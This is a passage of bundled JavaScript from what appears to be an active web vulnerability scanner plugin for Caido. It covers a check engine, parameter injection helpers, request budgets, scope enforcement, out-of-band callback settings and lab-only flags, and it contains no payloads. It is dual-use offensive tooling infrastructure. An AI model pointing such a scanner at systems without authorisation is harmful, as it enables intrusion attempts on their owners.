// packages/engine/src/core/errors.ts
var CheckDefinitionErrorCode = {
  NO_STEPS_DEFINED: "NO_STEPS_DEFINED",
  NO_NEXT_STEP: "NO_NEXT_STEP",
  STEP_NOT_FOUND: "STEP_NOT_FOUND",
  INVALID_SEVERITY: "INVALID_SEVERITY"
};
var CheckDefinitionError = class extends Error {
  code;
  constructor(message, code) {
    super(message);
    this.name = "CheckDefinitionError";
    this.code = code;
  }
};

// packages/engine/src/core/define-check.ts
var defineCheck = (build) => {
  const steps = /* @__PURE__ */ new Map();
  const step = (name, action) => {
    steps.set(name, { name, action });
  };
  const { metadata, dedupeKey, initState, when, output, runOnDiscoveredTarget } = build({ step });
  const create = (context) => {
    if (steps.size === 0) {
      throw new CheckDefinitionError(
        "No steps defined for check",
        CheckDefinitionErrorCode.NO_STEPS_DEFINED
      );
    }
    const initialState = initState !== void 0 ? initState() : {};
    const runState = {
      state: initialState,
      nextStep: steps.keys().next().value ?? void 0,
      findings: []
    };
    const tick = async () => {
      if (runState.nextStep === void 0) {
        throw new CheckDefinitionError(
          "No next step",
          CheckDefinitionErrorCode.NO_NEXT_STEP
        );
      }
      const step2 = steps.get(runState.nextStep);
      if (!step2) {
        throw new CheckDefinitionError(
          `Step ${runState.nextStep} not found`,
          CheckDefinitionErrorCode.STEP_NOT_FOUND
        );
      }
      const result4 = await step2.action(runState.state, context);
      if (result4.findings !== void 0 && result4.findings.length > 0) {
        const allowedSeverities = metadata.severities;
        const invalidSeverities = result4.findings.filter(
          (finding) => !allowedSeverities.includes(finding.severity)
        );
        if (invalidSeverities.length > 0) {
          throw new CheckDefinitionError(
            `Invalid severity received for check ${metadata.id}.`,
            CheckDefinitionErrorCode.INVALID_SEVERITY
          );
        }
        runState.findings.push(...result4.findings);
      }
      switch (result4.kind) {
        case "Done":
          runState.nextStep = void 0;
          if (result4.state !== void 0) {
            runState.state = result4.state;
          }
          return { status: "done", findings: result4.findings };
        case "Continue":
          runState.state = result4.state;
          runState.nextStep = result4.nextStep;
          return { status: "continue", findings: result4.findings };
      }
    };
    return {
      metadata,
      tick,
      getFindings: () => runState.findings,
      getOutput: () => output && output({ state: runState.state, context }),
      getTarget: () => context.target,
      getCurrentStepName: () => runState.nextStep,
      getCurrentState: () => runState.state
    };
  };
  return {
    metadata,
    create,
    dedupeKey,
    when,
    runOnDiscoveredTarget
  };
};

// packages/engine/src/core/parameter.ts
function extractQueryParameters(request) {
  const query = request.getQuery();
  if (!query) return [];
  const params = new URLSearchParams(query);
  const result4 = [];
  for (const [name, value] of params.entries()) {
    if (name !== "") {
      result4.push({ name, value });
    }
  }
  return result4;
}
function extractBodyParameters(request) {
  const body = request.getBody()?.toText();
  if (!body) return [];
  try {
    const params = new URLSearchParams(body);
    const result4 = [];
    for (const [name, value] of params.entries()) {
      if (name !== "") {
        result4.push({ name, value });
      }
    }
    return result4;
  } catch {
    return [];
  }
}
function createInject(options) {
  const { baseRequest, name, source } = options;
  return (newValue) => {
    const requestSpec = baseRequest.toSpec();
    switch (source) {
      case "query": {
        const currentQuery = baseRequest.getQuery();
        const params = new URLSearchParams(currentQuery);
        params.set(name, newValue);
        requestSpec.setQuery(params.toString());
        break;
      }
      case "body": {
        const body = baseRequest.getBody()?.toText();
        if (body === void 0) return requestSpec;
        try {
          const params = new URLSearchParams(body);
          params.set(name, newValue);
          requestSpec.setBody(params.toString());
        } catch {
        }
        break;
      }
      case "header": {
        requestSpec.setHeader(name, newValue);
        break;
      }
    }
    return requestSpec;
  };
}
function extractParameters(request, options = {}) {
  const parameters = [];
  for (const { name, value } of extractQueryParameters(request)) {
    parameters.push({
      name,
      value,
      source: "query",
      inject: createInject({ baseRequest: request, name, source: "query" })
    });
  }
  const requestBody = request.getBody();
  if (request.getMethod().toUpperCase() !== "GET" && requestBody !== void 0) {
    for (const { name, value } of extractBodyParameters(request)) {
      parameters.push({
        name,
        value,
        source: "body",
        inject: createInject({ baseRequest: request, name, source: "body" })
      });
    }
  }
  const responseBody = options.responseBody;
  if (options.reflected === true && responseBody !== void 0) {
    return parameters.filter(
      (parameter) => responseBody.includes(parameter.value)
    );
  }
  return parameters;
}

// packages/engine/src/core/target-accessor.ts
function createTargetAccessor(target) {
  return {
    hasParameters: () => {
      const query = target.request.getQuery();
      const hasQueryParams = query !== void 0 && query !== "";
      const hasBody = target.request.getBody() !== void 0;
      return hasQueryParams || hasBody;
    }
  };
}

// packages/engine/src/core/request-policy.ts
var defaultSleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
var RequestPolicy = class {
  maxRequests;
  delayMs;
  maxConsecutiveServerErrors;
  sleep;
  requests = 0;
  consecutiveServerErrors = 0;
  stopped;
  constructor(options = {}) {
    this.maxRequests = options.maxRequests ?? 1e4;
    this.delayMs = options.delayMs ?? 0;
    this.maxConsecutiveServerErrors = options.maxConsecutiveServerErrors ?? 3;
    this.sleep = options.sleep ?? defaultSleep;
  }
  async beforeRequest(_checkID) {
    if (this.stopped !== void 0) throw new Error(this.stopped);
    if (this.requests >= this.maxRequests) {
      this.stopped = "Request limit reached";
      throw new Error(this.stopped);
    }
    if (this.delayMs > 0) await this.sleep(this.delayMs);
    this.requests += 1;
    if (this.requests >= this.maxRequests) this.stopped = "Request limit reached";
  }
  async afterResponse(outcome, retryAfterMs2) {
    if (outcome === "rate-limit") {
      if (retryAfterMs2 !== void 0 && retryAfterMs2 > 0) await this.sleep(retryAfterMs2);
      return;
    }
    if (outcome === "server-error") {
      this.consecutiveServerErrors += 1;
      if (this.consecutiveServerErrors >= this.maxConsecutiveServerErrors) {
        this.stopped = "Too many consecutive server errors";
      }
      return;
    }
    if (outcome === "success") this.consecutiveServerErrors = 0;
  }
  stopReason() {
    return this.stopped;
  }
  requestsSent() {
    return this.requests;
  }
};

// packages/engine/src/core/registry.ts
function createRegistry() {
  const checks2 = [];
  return {
    register: (check) => {
      checks2.push(check);
    },
    create: (sdk, config) => {
      const findings = [];
      const listeners = /* @__PURE__ */ new Map();
      let cancelled = false;
      let paused = false;
      let resumeWaiters = [];
      const wake = () => {
        const waiters = resumeWaiters;
        resumeWaiters = [];
        for (const resolve of waiters) resolve();
      };
      const waitIfPaused = async () => {
        while (paused && !cancelled) await new Promise((resolve) => resumeWaiters.push(resolve));
      };
      let dedupeKeys = /* @__PURE__ */ new Map();
      const history = [];
      const scopes = config.scopeIDs.length > 0 ? config.scopeIDs : void 0;
      let requestLogId = 0;
      let requestLimitReached = false;
      const maxRequests = Math.min(Math.max(config.maxRequests ?? 2e3, 1), 1e4);
      const requestPolicy = new RequestPolicy({ maxRequests, delayMs: config.requestsDelayMs });
      const createScopedSdk = (checkID, targetRequestID, progress) => {
        const scopedRequests = new Proxy(sdk.requests, {
          get(target, property) {
            if (property === "send") {
              return async (spec, options) => {
                await waitIfPaused();
                if (!("getMethod" in spec) || !(scopes === void 0 ? target.inScope(spec) : target.inScope(spec, scopes))) {
                  throw new Error("Active request blocked: outside Caido scope");
                }
                if (cancelled) throw new Error("Scan cancelled");
                if (requestLimitReached) throw new Error("Request limit reached");
                try {
                  await requestPolicy.beforeRequest(checkID);
                } catch (error) {
                  requestLimitReached = true;
                  paused = false;
                  wake();
                  throw error;
                }
                const at = Date.now();
                const log = {
                  id: ++requestLogId,
                  at,
                  checkID,
                  method: spec.getMethod(),
                  host: spec.getHost(),
                  path: spec.getPath().slice(0, 180)
                };
                runnable.emit("scan:request-log", { ...log, status: "pending" });
                progress.requestsSent += 1;
                runnable.emit("scan:check-progress", {
                  checkID,
                  targetRequestID,
                  stepName: progress.stepName,
                  requestsSent: progress.requestsSent
                });
                try {
                  const timeoutMs = Math.min(Math.max((config.requestTimeout ?? 120) * 1e3, 1e3), 3e4);
                  const result4 = await target.send(spec, { ...options, timeouts: { global: timeoutMs } });
                  const responseCode = result4.response?.getCode();
                  if (responseCode === 429 || responseCode === 503) {
                    const retryAfter = result4.response?.getHeader("Retry-After")?.[0];
                    const seconds = retryAfter === void 0 ? 60 : Number(retryAfter);
                    await requestPolicy.afterResponse("rate-limit", Number.isFinite(seconds) ? Math.max(1, seconds * 1e3) : 6e4);
                  } else if (responseCode !== void 0 && responseCode >= 500) {
                    await requestPolicy.afterResponse("server-error");
                  } else {
                    await requestPolicy.afterResponse("success");
                  }
                  if (requestPolicy.stopReason() !== void 0) {
                    requestLimitReached = true;
                    paused = false;
                    wake();
                  }
                  runnable.emit("scan:request-log", {
                    ...log,
                    status: "completed",
                    responseCode,
                    responseBytes: result4.response?.getBody()?.length,
                    durationMs: Date.now() - at
                  });
                  return result4;
                } catch (error) {
                  await requestPolicy.afterResponse("failure");
                  if (requestPolicy.stopReason() !== void 0) {
                    requestLimitReached = true;
                    paused = false;
                    wake();
                  }
                  runnable.emit("scan:request-log", {
                    ...log,
                    status: "failed",
                    durationMs: Date.now() - at,
                    error: error instanceof Error && /timeout/i.test(error.message) ? "Timeout" : "Falha no envio"
                  });
                  throw error;
                }
              };
            }
            return Reflect.get(target, property, target);
          }
        });
        return new Proxy(sdk, {
          get(target, property) {
            if (property === "requests") return scopedRequests;
            return Reflect.get(target, property, target);
          }
        });
      };
      const runnable = {
        async run(requestIDs) {
          runnable.emit("scan:started", {});
          const queue = requestIDs.map((requestID) => ({ requestID, discovered: false }));
          const queuedIDs = new Set(requestIDs);
          const maxDiscovered = Math.min(Math.max(config.maxDiscoveredTargets ?? 20, 0), 100);
          let discoveredQueued = 0;
          const enqueueDiscovered = (requestID) => {
            if (cancelled || requestLimitReached || discoveredQueued >= maxDiscovered || queuedIDs.has(requestID)) return;
            queuedIDs.add(requestID);
            discoveredQueued += 1;
            queue.push({ requestID, discovered: true });
          };
          let queueIndex = 0;
          while (queueIndex < queue.length) {
            const queued = queue[queueIndex++];
            if (!queued) break;
            const { requestID, discovered } = queued;
            await waitIfPaused();
            if (cancelled || requestLimitReached) break;
            const reqResponse = await sdk.requests.get(requestID);
            if (!reqResponse) continue;
            if (!(scopes === void 0 ? sdk.requests.inScope(reqResponse.request) : sdk.requests.inScope(reqResponse.request, scopes))) continue;
            const target = {
              request: reqResponse.request,
              response: reqResponse.response
            };
            const applicableChecks = discovered ? checks2.filter((check) => check.runOnDiscoveredTarget) : checks2;
            if (discovered) {
              runnable.emit("scan:target-discovered", { requestID, checksTotal: applicableChecks.length });
            }
            let cursor = 0;
            const worker = async () => {
              while (cursor < applicableChecks.length && !cancelled && !requestLimitReached) {
                await waitIfPaused();
                if (cancelled || requestLimitReached) break;
                const check = applicableChecks[cursor++];
                if (!check) break;
                const checkID = check.metadata.id;
                try {
                  if (check.when && !check.when(target)) {
                    runnable.emit("scan:check-skipped", { checkID, targetRequestID: requestID });
                    continue;
                  }
                  if (check.dedupeKey) {
                    const key = check.dedupeKey(target);
                    const existing = dedupeKeys.get(checkID);
                    if (existing?.has(key)) {
                      runnable.emit("scan:check-skipped", { checkID, targetRequestID: requestID });
                      continue;
                    }
                    if (!existing) dedupeKeys.set(checkID, /* @__PURE__ */ new Set());
                    dedupeKeys.get(checkID).add(key);
                  }
                } catch (error) {
                  runnable.emit("scan:check-failed", {
                    checkID,
                    targetRequestID: requestID,
                    errorCode: "PRECHECK_ERROR",
                    errorMessage: error instanceof Error ? error.message : "Unknown precheck error"
                  });
                  continue;
                }
                runnable.emit("scan:check-started", { checkID, targetRequestID: requestID });
                const progress = { stepName: "starting", requestsSent: 0 };
                try {
                  const context = {
                    target,
                    sdk: createScopedSdk(checkID, requestID, progress),
                    runtime: {
                      discovery: { enqueue: enqueueDiscovered },
                      html: { parse: async () => ({}) },
                      dependencies: { get: () => void 0 }
                    },
                    config
                  };
                  const task = check.create(context);
                  progress.stepName = task.getCurrentStepName() ?? "starting";
                  await waitIfPaused();
                  let result4 = await task.tick();
                  while (result4.status === "continue" && !cancelled && !requestLimitReached) {
                    await waitIfPaused();
                    if (cancelled || requestLimitReached) break;
                    progress.stepName = task.getCurrentStepName() ?? "running";
                    runnable.emit("scan:check-progress", {
                      checkID,
                      targetRequestID: requestID,
                      stepName: progress.stepName,
                      requestsSent: progress.requestsSent
                    });
                    result4 = await task.tick();
                  }
                  const checkFindings = task.getFindings();
                  for (const finding of checkFindings) {
                    findings.push(finding);
                    runnable.emit("scan:finding", { targetRequestID: requestID, checkID, finding });
                  }
                  runnable.emit("scan:check-finished", { checkID, targetRequestID: requestID });
                } catch (error) {
                  runnable.emit("scan:check-failed", {
                    checkID,
                    targetRequestID: requestID,
                    errorCode: "RUNTIME_ERROR",
                    errorMessage: error instanceof Error ? error.message : "Unknown error"
                  });
                }
              }
            };
            const threads = Math.min(Math.max(config.concurrentChecks, 1), 4, applicableChecks.length);
            await Promise.all(Array.from({ length: threads }, () => worker()));
          }
          if (cancelled) {
            runnable.emit("scan:interrupted", { reason: "Cancelled" });
            return { kind: "Interrupted", reason: "Cancelled", findings };
          }
          if (requestLimitReached) {
            runnable.emit("scan:interrupted", { reason: "RequestLimit" });
            return { kind: "Interrupted", reason: "RequestLimit", findings };
          }
          runnable.emit("scan:finished", {});
          return { kind: "Finished", findings };
        },
        async estimate(requestIDs) {
          return { kind: "Ok", checksTotal: checks2.length * requestIDs.length };
        },
        async cancel() {
          cancelled = true;
          paused = false;
          wake();
        },
        pause() {
          paused = true;
        },
        resume() {
          paused = false;
          wake();
        },
        externalDedupeKeys(external) {
          dedupeKeys = external;
        },
        getExecutionHistory() {
          return history;
        },
        on(event, callback) {
          const existing = listeners.get(event) ?? [];
          existing.push(callback);
          listeners.set(event, existing);
        },
        emit(event, data) {
          const callbacks = listeners.get(event) ?? [];
          for (const cb of callbacks) {
            try {
              cb(data);
            } catch {
            }
          }
        }
      };
      return runnable;
    }
  };
}

// packages/shared/dist/index.js
var Severity = {
  INFO: "info",
  LOW: "low",
  MEDIUM: "medium",
  HIGH: "high",
  CRITICAL: "critical"
};
var ScanAggressivity = {
  LOW: "low",
  MEDIUM: "medium",
  HIGH: "high"
};
function createPrefixedRandomId(prefix) {
  return prefix + Math.random().toString(36).substring(2, 15);
}
var DNSHOOK_ZONE = /^[a-f0-9-]{36}\.dnshook\.site$/;
var DNS_ZONE = /^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/;
function defaultMotorConfig() {
  return {
    mode: "active-bounded",
    maxRequests: 1e4,
    maxVariantsPerFamily: 250,
    timingThresholdMs: 4500,
    seed: "offensia",
    oob: {
      provider: "dnshook",
      zones: [],
      callbackApiUrl: "",
      pollTimeoutMs: 18e4,
      maxEvents: 100
    },
    browser: {
      enabled: false,
      executablePath: "chromium",
      maxPages: 8,
      allowedOrigins: []
    },
    identities: { syntheticObjectRequestIDs: [] },
    lab: {
      enabled: false,
      allowRawDesync: false,
      allowCommandProof: false,
      allowUploadExecution: false,
      maxParallel: 2
    }
  };
}
function boundedInteger(value, name, min, max2) {
  if (!Number.isInteger(value) || value < min || value > max2) throw new Error(`${name} must be an integer between ${min} and ${max2}`);
  return value;
}
function normalizeZones(input, provider) {
  const zones = [...new Set((input.zones ?? []).map((zone) => zone.trim().toLowerCase().replace(/\.$/, "")).filter(Boolean))];
  if (zones.length > 10) throw new Error("A maximum of 10 OOB zones is allowed");
  for (const zone of zones) {
    if (provider === "dnshook" && !DNSHOOK_ZONE.test(zone)) throw new Error(`Invalid DNSHook zone: ${zone}`);
    if (provider === "generic-json" && !DNS_ZONE.test(zone)) throw new Error(`Invalid OOB zone: ${zone}`);
  }
  return zones;
}
function normalizeCallbackUrl(input) {
  const callbackApiUrl = (input.callbackApiUrl ?? "").trim();
  if (input.provider === "dnshook") return callbackApiUrl;
  if (!callbackApiUrl.includes("{zone}")) throw new Error("The callback API URL must include {zone}");
  const parsed = new URL(callbackApiUrl.replaceAll("{zone}", "example.org"));
  const local = [
    "localhost",
    "127.0.0.1",
    "[::1]"
  ].includes(parsed.hostname);
  if (parsed.protocol !== "https:" && !(parsed.protocol === "http:" && local)) throw new Error("The callback API must use HTTPS or HTTP on localhost");
  return callbackApiUrl;
}
function normalizeMotorConfig(input = {}) {
  const defaults = defaultMotorConfig();
  const provider = input.oob?.provider ?? defaults.oob.provider;
  const browserEnabled = input.browser?.enabled ?? defaults.browser.enabled;
  const labEnabled = input.lab?.enabled ?? defaults.lab.enabled;
  return {
    mode: input.mode ?? defaults.mode,
    maxRequests: boundedInteger(input.maxRequests ?? defaults.maxRequests, "maxRequests", 1, 1e4),
    maxVariantsPerFamily: boundedInteger(input.maxVariantsPerFamily ?? defaults.maxVariantsPerFamily, "maxVariantsPerFamily", 1, 1e4),
    timingThresholdMs: boundedInteger(input.timingThresholdMs ?? defaults.timingThresholdMs, "timingThresholdMs", 1, 12e4),
    seed: input.seed ?? defaults.seed,
    oob: {
      provider,
      zones: normalizeZones(input.oob ?? {}, provider),
      callbackApiUrl: normalizeCallbackUrl(input.oob ?? {}),
      pollTimeoutMs: boundedInteger(input.oob?.pollTimeoutMs ?? defaults.oob.pollTimeoutMs, "oob.pollTimeoutMs", 1e3, 6e5),
      maxEvents: boundedInteger(input.oob?.maxEvents ?? defaults.oob.maxEvents, "oob.maxEvents", 1, 1e3)
    },
    browser: {
      enabled: browserEnabled,
      executablePath: (input.browser?.executablePath ?? defaults.browser.executablePath).trim(),
      maxPages: boundedInteger(input.browser?.maxPages ?? defaults.browser.maxPages, "browser.maxPages", 1, 64),
      allowedOrigins: input.browser?.allowedOrigins ?? defaults.browser.allowedOrigins
    },
    identities: {
      accountARequestID: input.identities?.accountARequestID,
      accountBRequestID: input.identities?.accountBRequestID,
      syntheticObjectRequestIDs: input.identities?.syntheticObjectRequestIDs ?? defaults.identities.syntheticObjectRequestIDs
    },
    lab: {
      enabled: labEnabled,
      allowRawDesync: input.lab?.allowRawDesync ?? defaults.lab.allowRawDesync,
      allowCommandProof: input.lab?.allowCommandProof ?? defaults.lab.allowCommandProof,
      allowUploadExecution: input.lab?.allowUploadExecution ?? defaults.lab.allowUploadExecution,
      maxParallel: boundedInteger(input.lab?.maxParallel ?? defaults.lab.maxParallel, "lab.maxParallel", 1, 5)
    }
  };
}

// packages/engine/src/utils/flow.ts
var continueWith = (params) => {
  return {
    kind: "Continue",
    nextStep: params.nextStep,
    state: params.state,
    findings: params.findings
  };
};
var done = (params) => {
  return {
    kind: "Done",
    findings: params?.findings,
    state: params?.state
  };
};

// packages/backend/src/stores/checks.ts
var ChecksStore = class _ChecksStore {
  static instance;
  checks = [];
  static get() {
    if (_ChecksStore.instance === void 0) {
      _ChecksStore.instance = new _ChecksStore();
    }
    return _ChecksStore.instance;
  }
  register(...checks2) {
    this.checks.push(...checks2);
  }
  getAll() {
    return this.checks;
  }
  getMetadata() {
    return this.checks.map((check) => check.metadata);
  }
  select(options) {
    return this.checks.filter((check) => {
      if (check.metadata.type !== options.type) return false;
      const override = options.overrides?.[check.metadata.id];
      if (override !== void 0 && !override.enabled) return false;
      return true;
    });
  }
};

// packages/backend/src/stores/config.ts
var DEFAULT_SEVERITIES = [
  "info",
  "low",
  "medium",
  "high",
  "critical"
];
function defaultConfig() {
  return {
    scanMode: "medium",
    activeOverrides: {},
    passive: {
      enabled: true,
      aggressivity: ScanAggressivity.LOW,
      scopeIDs: [],
      concurrentTargets: 2,
      concurrentRequests: 5,
      severities: DEFAULT_SEVERITIES,
      overrides: {}
    },
    requestTimeout: 120,
    motor: defaultMotorConfig(),
    defaults: {
      aggressivity: ScanAggressivity.MEDIUM,
      concurrentChecks: 1,
      allowLoginSqlProbes: false,
      concurrentRequests: 10,
      concurrentTargets: 3,
      requestsDelayMs: 0
    }
  };
}
var ConfigStore = class _ConfigStore {
  static instance;
  config = defaultConfig();
  static get() {
    if (_ConfigStore.instance === void 0) {
      _ConfigStore.instance = new _ConfigStore();
    }
    return _ConfigStore.instance;
  }
  async initialize(_sdk) {
  }
  async switchProject(_projectId) {
  }
  getUserConfig() {
    return this.config;
  }
  updateUserConfig(config) {
    const defaults = config.defaults;
    if (defaults) {
      const threads = defaults.concurrentChecks;
      if (threads !== void 0 && (!Number.isInteger(threads) || threads < 1 || threads > 4)) {
        throw new Error("Threads must be between 1 and 4");
      }
      if (defaults.allowLoginSqlProbes !== void 0 && typeof defaults.allowLoginSqlProbes !== "boolean") {
        throw new Error("Login SQL probes flag must be boolean");
      }
    }
    this.config = {
      ...this.config,
      ...config,
      motor: config.motor === void 0 ? this.config.motor : normalizeMotorConfig(config.motor),
      defaults: { ...this.config.defaults, ...defaults }
    };
    return this.config;
  }
};

// packages/backend/src/stores/findings.ts
var FindingsStore = class _FindingsStore {
  static instance;
  findings = [];
  seen = /* @__PURE__ */ new Set();
  static get() {
    if (_FindingsStore.instance === void 0) {
      _FindingsStore.instance = new _FindingsStore();
    }
    return _FindingsStore.instance;
  }
  add(finding) {
    const sensitive = finding.checkID === "sensitive-discoverer" || finding.checkID === "secrets-disclosure" || finding.checkID === "serialized-data-marker";
    const hostLevel = finding.checkID === "eol-components" || finding.checkID === "java-deser-watch";
    const key = sensitive ? `${finding.checkID}::${finding.host ?? ""}::${finding.path ?? ""}::${finding.name}::${finding.description}` : hostLevel ? `${finding.checkID}::${finding.host ?? ""}::${finding.name}` : `${finding.checkID}::${finding.host ?? ""}::${finding.path ?? ""}::${finding.name}`;
    if (this.seen.has(key)) return false;
    this.seen.add(key);
    this.findings.push(finding);
    return true;
  }
  getAll() {
    return this.findings;
  }
  clear() {
    this.findings = [];
    this.seen.clear();
  }
};

// packages/backend/src/stores/scanner.ts
var ScannerStore = class _ScannerStore {
  static instance;
  sessions = /* @__PURE__ */ new Map();
  runnables = /* @__PURE__ */ new Map();
  static get() {
    if (_ScannerStore.instance === void 0) {
      _ScannerStore.instance = new _ScannerStore();
    }
    return _ScannerStore.instance;
  }
  async initialize(_sdk) {
  }
  async switchProject(_projectId) {
    this.sessions.clear();
    this.runnables.clear();
  }
  addSession(session) {
    this.sessions.set(session.id, session);
  }
  getSession(id) {
    return this.sessions.get(id);
  }
  getSessions() {
    return Array.from(this.sessions.values());
  }
  deleteSession(id) {
    this.sessions.delete(id);
    this.runnables.delete(id);
  }
  addRunnable(id, runnable) {
    this.runnables.set(id, runnable);
  }
  getRunnable(id) {
    return this.runnables.get(id);
  }
  listRunningSessionIds() {
    return this.getSessions().filter((s) => s.status === "running" || s.status === "paused" || s.status === "stopping").map((s) => s.id);
  }
  interruptSession(id, reason, _trace) {
    const session = this.sessions.get(id);
    if (session) {
      session.status = "cancelled";
      session.interruptReason = reason;
    }
  }
};

// packages/backend/src/stores/queue.ts
var QueueStore = class _QueueStore {
  static instance;
  tasks = /* @__PURE__ */ new Map();
  runnables = /* @__PURE__ */ new Map();
  projectId;
  passiveTaskQueue;
  static get() {
    if (_QueueStore.instance === void 0) {
      _QueueStore.instance = new _QueueStore();
    }
    return _QueueStore.instance;
  }
  switchProject(projectId) {
    this.projectId = projectId;
    this.tasks.clear();
  }
  setPassiveTaskQueue(queue) {
    this.passiveTaskQueue = queue;
  }
  addTask(id, request) {
    this.tasks.set(id, {
      id,
      request,
      status: "pending",
      executedChecks: []
    });
  }
  updateTaskStatus(id, status, _detail) {
    const task = this.tasks.get(id);
    if (task) task.status = status;
  }
  addExecutedCheck(id, checkID) {
    const task = this.tasks.get(id);
    if (task && !task.executedChecks.includes(checkID)) {
      task.executedChecks.push(checkID);
    }
  }
  addActiveRunnable(id, runnable) {
    this.runnables.set(id, runnable);
  }
  removeActiveRunnable(id) {
    this.runnables.delete(id);
  }
  getTasks() {
    return Array.from(this.tasks.values());
  }
  getTask(id) {
    return this.tasks.get(id);
  }
  clearTasks() {
    this.tasks.clear();
  }
};

// packages/backend/src/stores/coverage.ts
var NEGATIVE_REVISIT = ["deploy", "commit", "parser_changes", "guard_changes", "identity_or_scope_changes"];
var SUSPECTED_REVISIT = ["new_evidence", "retry_after_environment_change"];
var VALIDATED_REVISIT = ["deploy", "commit", "guard_changes", "parser_changes"];
var INCONCLUSIVE_REVISIT = ["new_evidence", "retry_after_environment_change", "configuration_changed"];
var NOT_APPLICABLE_REVISIT = ["identity_or_scope_changes"];
function rank(status) {
  if (status === "validated") return 4;
  if (status === "suspected") return 3;
  if (status === "inconclusive") return 2;
  if (status === "tested_negative") return 1;
  return 0;
}
function revisitFor(status) {
  if (status === "validated") return [...VALIDATED_REVISIT];
  if (status === "suspected") return [...SUSPECTED_REVISIT];
  if (status === "inconclusive") return [...INCONCLUSIVE_REVISIT];
  if (status === "not-applicable") return [...NOT_APPLICABLE_REVISIT];
  return [...NEGATIVE_REVISIT];
}
var CoverageStore = class _CoverageStore {
  static instance;
  currentProject = "default";
  projects = /* @__PURE__ */ new Map();
  static get() {
    this.instance ??= new _CoverageStore();
    return this.instance;
  }
  switchProject(projectID) {
    this.currentProject = projectID ?? "default";
  }
  clear() {
    this.projects.get(this.currentProject)?.clear();
  }
  cells() {
    const cells = this.projects.get(this.currentProject) ?? /* @__PURE__ */ new Map();
    this.projects.set(this.currentProject, cells);
    return cells;
  }
  record(checkID, status, targetRequestID) {
    const cells = this.cells();
    const current = cells.get(checkID);
    if (current && rank(current.status) > rank(status)) return;
    cells.set(checkID, {
      status,
      evidenceRequestID: targetRequestID,
      revisitWhen: revisitFor(status),
      stale: false,
      confidence: status === "validated" ? "high" : status === "suspected" ? "medium" : "low"
    });
  }
  recordNegative(checkID, targetRequestID) {
    this.record(checkID, "tested_negative", targetRequestID);
  }
  recordCompletion(checkID, targetRequestID, status = "tested_negative") {
    this.record(checkID, status, targetRequestID);
  }
  recordFinding(checkID, targetRequestID, status) {
    this.record(
      checkID,
      status === "validated" || status === "exploitable" ? "validated" : status === "inconclusive" ? "inconclusive" : "suspected",
      targetRequestID
    );
  }
  recordFailure(checkID, targetRequestID) {
    this.record(checkID, "suspected", targetRequestID);
  }
  get(checkID) {
    return this.cells().get(checkID);
  }
  markAllStale(reason) {
    for (const cell of this.cells().values()) {
      cell.stale = true;
      if (!cell.revisitWhen.includes(reason)) cell.revisitWhen.push(reason);
    }
  }
};

// packages/backend/src/sdk.ts
var sdkInstance;
function setSDK(sdk) {
  sdkInstance = sdk;
}
function getSDK() {
  if (sdkInstance === void 0) {
    throw new Error("SDK not initialized");
  }
  return sdkInstance;
}

// packages/backend/src/utils/validation.ts
function validationStatusFor(finding) {
  return finding.validationStatus ?? (finding.severity === "info" ? "informational" : "suspected");
}

// packages/backend/src/api/index.ts
function scanBudgetForProfile(profile) {
  switch (profile) {
    case "light":
      return { maxRequests: 600, maxDiscoveredTargets: 5 };
    case "medium":
      return { maxRequests: 2500, maxDiscoveredTargets: 20 };
    case "aggressive":
      return { maxRequests: 5e3, maxDiscoveredTargets: 50 };
    case "try-harder":
      return { maxRequests: 8e3, maxDiscoveredTargets: 75 };
    case "bug-bounty":
      return { maxRequests: 1e4, maxDiscoveredTargets: 100 };
    case "passive":
      return { maxRequests: 0, maxDiscoveredTargets: 0 };
  }
}
function apiGetChecks() {
  return ChecksStore.get().getMetadata();
}
function apiGetUserConfig() {
  return ConfigStore.get().getUserConfig();
}
function apiGetCoverage() {
  const coverage = CoverageStore.get();
  return ChecksStore.get().getMetadata().map((check) => {
    const cell = coverage.get(check.id);
    return {
      surface: check.id,
      checkID: check.id,
      status: cell?.status ?? "not_tested",
      ...cell ? {
        confidence: cell.confidence,
        evidenceRequestID: cell.evidenceRequestID,
        revisitWhen: cell.revisitWhen,
        stale: cell.stale
      } : {}
    };
  });
}
function apiUpdateUserConfig(_sdk, config) {
  const updated = ConfigStore.get().updateUserConfig(config);
  CoverageStore.get().markAllStale("configuration_changed");
  return updated;
}
function apiGetQueueTasks() {
  return QueueStore.get().getTasks();
}
function apiGetQueueTask(_sdk, id) {
  return QueueStore.get().getTask(id);
}
function apiClearQueueTasks() {
  QueueStore.get().clearTasks();
}
function apiGetScanSessions() {
  return ScannerStore.get().getSessions();
}
function apiGetScanSession(_sdk, id) {
  return ScannerStore.get().getSession(id);
}
function apiGetFindings() {
  return FindingsStore.get().getAll();
}
function apiClearFindings() {
  FindingsStore.get().clear();
}
async function apiStartActiveScan(_sdk, requestIDs) {
  const sdk = getSDK();
  const configStore = ConfigStore.get();
  const checksStore = ChecksStore.get();
  const scannerStore = ScannerStore.get();
  const findingsStore = FindingsStore.get();
  const userConfig = configStore.getUserConfig();
  if (userConfig.scanMode === "passive") {
    throw new Error("Passive profile selected; active scan is disabled");
  }
  if (requestIDs.length === 0) throw new Error("No requests selected for active scan");
  for (const id of requestIDs) {
    const entry = await sdk.requests.get(id);
    if (!entry || !sdk.requests.inScope(entry.request)) {
      throw new Error(`Active scan blocked: request ${id} is missing or outside Caido scope`);
    }
  }
  const activeChecks = checksStore.select({ type: "active", overrides: userConfig.activeOverrides });
  const passiveChecks = checksStore.select({ type: "passive", overrides: userConfig.passive.overrides });
  const allChecks = [...activeChecks, ...passiveChecks];
  const budget = scanBudgetForProfile(userConfig.scanMode);
  const registry = createRegistry();
  for (const check of allChecks) {
    registry.register(check);
  }
  const config = {
    aggressivity: userConfig.scanMode === "light" ? ScanAggressivity.LOW : userConfig.scanMode === "medium" ? ScanAggressivity.MEDIUM : ScanAggressivity.HIGH,
    profile: userConfig.scanMode,
    scopeIDs: [],
    concurrentChecks: userConfig.defaults.concurrentChecks,
    maxRequests: budget.maxRequests,
    maxDiscoveredTargets: budget.maxDiscoveredTargets,
    allowLoginSqlProbes: userConfig.defaults.allowLoginSqlProbes,
    concurrentRequests: userConfig.defaults.concurrentRequests,
    concurrentTargets: userConfig.defaults.concurrentTargets,
    requestsDelayMs: userConfig.defaults.requestsDelayMs,
    scanTimeout: 30 * 60,
    checkTimeout: 5 * 60,
    requestTimeout: userConfig.requestTimeout,
    motor: userConfig.motor,
    severities: ["info", "low", "medium", "high", "critical"]
  };
  const runnable = registry.create(sdk, config);
